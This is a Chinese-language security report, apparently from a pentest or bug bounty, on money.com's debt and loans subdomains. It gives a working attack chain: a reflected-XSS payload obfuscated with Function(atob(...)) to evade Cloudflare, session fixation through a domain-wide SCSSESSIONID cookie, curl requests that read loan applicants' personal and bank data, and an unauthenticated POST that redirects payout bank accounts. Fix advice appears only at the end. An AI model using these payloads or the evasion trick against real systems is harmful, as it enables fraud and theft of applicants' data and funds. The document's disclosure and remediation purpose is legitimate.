# money.com /pr/{pcu}?url= 反射 + Domain=.money.com SCSSESSIONID → debt/loans 跨主机会话固定 + 放款账户改道

## 一句话
`/pr/{pcu}?url=` 把参数反射进内联脚本（无 CSP），可在官方源执行任意 JS 并写入
`Domain=.money.com` 的 `SCSSESSIONID`；`debt.money.com` / `loans.money.com` 首访时
**服务端原样沿用客户端传入的域级 SID**（不下发 Set-Cookie、不轮换、不覆盖成 host-only），
而 `?cmd=ExtApply&i_sid=&email=` 这条查找路径又正是按 `SCSSESSIONID` 绑定的。
于是任意**新访客**被一次 `*.money.com` 页面点击固定后，其贷款申请全档（masked SSN / DOB /
邮编 / 银行名 / 路由号 / 账号后四位）可被**只持该自建 SID 的任意干净客户端**在债务站或贷款站
读回，并据读到的 uuid 零 Cookie 改道放款银行账户。
把「须知道受害者 uuid」降为「一次点击 + 验证者自选会话 ID」。

## 受影响面
| 角色 | 端点 |
|---|---|
| 注入点（固定入口） | `https://money.com/pr/{pcu}?url=`（本例 `/pr/2`，内联脚本，无 CSP / 无 X-Frame-Options） |
| 被固定的会话 | `SCSSESSIONID`（debt.money.com / loans.money.com，Domain 作用域 `.money.com`） |
| 读档 | `https://debt.money.com/?cmd=ExtApply&i_sid=<sid>&email=<email>`（`loans.money.com` 同参同库） |
| 改放款账户 | `https://debt.money.com/?cmd=ExtApplyV2&skipscs=1&skipapi=1&skipip=1` `{"actionType":"update",...}` |
| 出款闸门 | `https://debt.money.com/?cmd=ExtSubmit&type=1` |

## 前置条件
1. `/pr/{pcu}?url=` 反射可用，匿名可达，响应无 CSP / 无 X-Frame-Options。
2. 受害者是**新访客**：浏览器内没有 debt/loans 的 host-only `SCSSESSIONID`
   （回头客不受影响，见「边界」）。
3. 站点前有 Cloudflare：明文字面量 payload 会被 challenge，须使用
   `Function(atob(base64))` 变体，并预热 `cf_clearance` / 选可过的出口。
4. 自选一个 SID（带唯一前缀便于识别与回收，例：`I2119002995D4C1E2448C39E…`）。
5. 全程只用自建 SID + 自建假数据，串行 ≥2.5s/发。

## 第 1 步 · apex 反射写入域级 SID
设 `b64` =
```
document.cookie='SCSSESSIONID=<SID>; domain=.money.com; path=/; max-age=31536000';document.title='SID='+document.cookie;
```
```
GET /pr/2?url=x%22%3BFunction(atob(%22<b64>%22))()%3Bthrow%200%3B%2F%2F HTTP/2
Host: money.com
```
（原始形态：`x";Function(atob("<b64>"))();throw 0;//`）

判据：
- 200 `text/html`，体积数万字节；无 CSP / XFO 响应头；
- 浏览器 `document.title` 变为 `SID=…SCSSESSIONID=<SID>…`；
- cookie jar：`{name:"SCSSESSIONID", value:"<SID>", domain:".money.com", path:"/"}`。

## 第 2 步 · 债务/贷款站首访不轮换
同一浏览器上下文依次导航：
```
GET https://debt.money.com/
GET https://loans.money.com/
```
判据：
- CDP `responseReceivedExtraInfo` 中**没有任何 `SCSSESSIONID` 的 set-cookie**；
- `document.cookie` 仍是自建 SID；jar 中只有 `domain=.money.com` 那一条；
- `document.cookie` 里出现带点域名的值即说明该 cookie 未被 host-only 覆盖。

阴性对照（说明「新访客」边界）：完全无 Cookie 直接 `GET https://debt.money.com/`
会由服务端下发 host-only `SCSSESSIONID`（`Domain=debt.money.com`）。

## 第 3 步 · 会话内建档（自建假数据，取 uuid）
```
POST https://debt.money.com/?cmd=ExtApplyV2&skipscs=1&skipapi=1&skipip=1 HTTP/2
Content-Type: application/json
Cookie: SCSSESSIONID=<SID>

{"actionType":"submit","fname":"Zq","lname":"Tprobe","email":"i21190.probe@example.org",
 "loanreqamt":2500,"haddress1":"2 Main St","hpostal":"10001","hcity":"New York","hstate":"NY",
 "hmonthsat":24,"ishowner":"no","licn":"D1599601","licst":"NY","contod":"1","dob":"1990-01-01",
 "ssn":"123456789","priincsrc":"1","isactmil":"no","ename":"Acme Corp","emonthsat":12,
 "payfreq":"2","netim":3000,"paynext":"2026-12-01","phhm":"2125550942","phwrk":"2125550943",
 "bname":"Probe Bank","baba":"111000025","bacc":"12340001","isdd":"yes","bmonthsat":12,
 "bacctype":"1","crscore":700,"loanreason":"debt","adstep":2,"i_sid":1458,"i_clid":1}
```
判据：`200 {"code":200,"message":"ok","uuid":"<UUID>","applicantId":<N>}`
（SSN 为全假测试值；记录归属由服务端绑在请求携带的 `SCSSESSIONID` 上。）

## 第 4 步 · 跨主机读全档（无需受害者 uuid）
两个**互不相干**的干净客户端（各自独立连接，一个打债务站、一个打贷款站），
都只带自建 SID：
```
curl -sS 'https://debt.money.com/?cmd=ExtApply&i_sid=1458&email=i21190.probe@example.org' \
     -H 'Cookie: SCSSESSIONID=<SID>'

curl -sS 'https://loans.money.com/?cmd=ExtApply&i_sid=1458&email=i21190.probe@example.org' \
     -H 'Cookie: SCSSESSIONID=<SID>'
```
期望（两站同 body，约 3545B）：
```json
{"code":200,"applicantId":746123845,
 "requestData":{"uuid":"05ded240-…","SCSSESSIONID":"<SID>",
                "bname":"Probe Bank","baba":"111000025","bacc":"****0001",
                "ssn":"*********","dob":"01/01/1990","hpostal":"10001"}}
```
判据汇总（三条同时成立 = 会话固定成立）：
1. 自建 SID 出现在受害浏览器发往 `*.money.com` 的 Cookie 头中（Domain 作用域生效）；
2. 首访目标站无 `Set-Cookie: SCSSESSIONID`、不轮换（cookie 值未被替换）；
3. 受害会话内的数据被只持该 SID 的第三方客户端读到（两站均可、同一 uuid）。

## 第 5 步 · 零 Cookie 改道放款账户
```
POST https://debt.money.com/?cmd=ExtApplyV2&skipscs=1&skipapi=1&skipip=1 HTTP/2
Content-Type: application/json
Origin: https://debt.money.com
（不带任何 Cookie）

{"actionType":"update","uuid":"<UUID>","bname":"Verify Test Bank",
 "baba":"021000021","bacc":"9998881666","bacctype":"1"}
```
判据：`200 {"code":200,"message":"ok"}`；回读 `bname/baba/bacc` 变为
`Verify Test Bank / 021000021 / ****1666`。
**收尾必须还原**为原值并回读复核（本例还原为 `Probe Bank / 111000025 / ****0001`）。
零 Cookie + 真 uuid 可写、假 uuid 回 `Site is undefined`，这一对是「确实命中指定对象」的最强判据。

## 第 6 步 · 出款闸门（记录上限，避免夸大）
```
POST https://debt.money.com/?cmd=ExtSubmit&type=1
{"uuid":"<UUID>","i_sid":1458}
→ 200 {"midFunnelSubmission":{"status":"submitError","reason":"processorNotFound"}}
```
申请状态无法推进 ⇒ 本链路**不能触发真实打款**，只到「放款账户可改道」。
（站点侧 `lookup_processor_type` 客户端不可写，25 个取值全部 `processorNotFound`。）

## 失败原因 / 边界（先查这几条再下结论）
| 现象 | 原因 | 处理 |
|---|---|---|
| 回头客带域级 SID 读不到（24B `{"code":"","message":""}`） | 服务端只取 Cookie 头**第一个** `SCSSESSIONID`，host-only 在 Domain 级之前 | 只对新访客成立；判定法见下 |
| payload 直接 403 / challenge 页 | CF 对明文字面量（`document.cookie=…`）挑战 | 用 `Function(atob(base64))` 变体；预热 cf_clearance；降速重试 |
| 首访出现 `Set-Cookie: SCSSESSIONID=…` | 服务端轮换/覆盖了客户端值（已被修复） | 链断，改找其它可执行 JS 的点或其它会话载体 |
| `/pr/` 响应加了 CSP 或 url 已转义 | 反射点被修 | 链断 |
| `ExtApply` 恒回 24B 空体 | `i_sid`/`email` 不匹配，或 SID 未绑定该记录 | 用建档时的同一 SID 与同一 email；`i_sid` 取真实站点 id（本例 1458） |
| `Site is undefined` | uuid 不存在/格式错 | 用第 3 步返回的真实 uuid |

**回头客阴性对照（实测）**：
```
① 全新上下文 GET https://debt.money.com/ → host-only SCSSESSIONID=SID_A
② 经 apex 写 Domain=.money.com 的 SID2
③ 回 debt 提交自建申请（uuid 38b2dc8e-…）
④ 干净客户端 GET ?cmd=ExtApply&i_sid=1458&email=… 分别带 SID_A / SID2
   SID_A → 200 / 3549B（读到记录，echo SCSSESSIONID=87mfibiitv…）
   SID2  → 24B {"code":"","message":""}
⇒ 只有「无既存 host-only cookie 的新访客」会被固定。
```

## 与既有条目的关系（不要混用）
| 条目 | 覆盖面 | 与本节差异 |
|---|---|---|
| `/pr/{pcu}?url=` 反射输出编码缺失 | 反射点本身（任意 JS / document.write） | 本节只用它作注入通道 |
| `car/home-insurance` 会话固定（`session.uuid`） | 保险比价前端 JWT 会话 | 同一手法、不同 cookie / 不同子系统 |
| `debt ExtApplyV2 uuid 唯一授权键` | 有 uuid 后的零 Cookie 写 | 本节补的是「**如何在没有受害者 uuid 时拿到它**」：固定 SID → 按 email 读档 |
| 本节 | `SCSSESSIONID` + debt/loans 贷款漏斗 | 固定 SID ⇒ 读档 ⇒ 改道放款账户，一条完整链 |

## 修复建议
1. debt/loans 首访强制服务端生成并轮换 `SCSSESSIONID`（`HttpOnly; Secure; SameSite=Lax`，host-only），
   永不接受客户端预置值。
2. `/pr/{pcu}` 对 `url` 参数做白名单/JSON 编码输出，补 CSP。
3. `ExtApply` / `ExtApplyV2` 的对象级授权绑定服务端会话，不以请求体 uuid 为授权键；
   放款账户变更强制二次核验。

## 证据留档
- 2026-11-12，Playwright(python313) + 系统 Chromium `--no-sandbox` 经平台记录代理访问真实
  `money.com` / `debt.money.com` / `loans.money.com`；`curl 8.x` 做干净客户端回读与字段改写。
- 全程仅自建 SID、自建假数据（示例 SSN 123456789 / 虚构地址 / example.org 邮箱），写后还原，
  未触碰任何真实申请人，未发生资金转移。
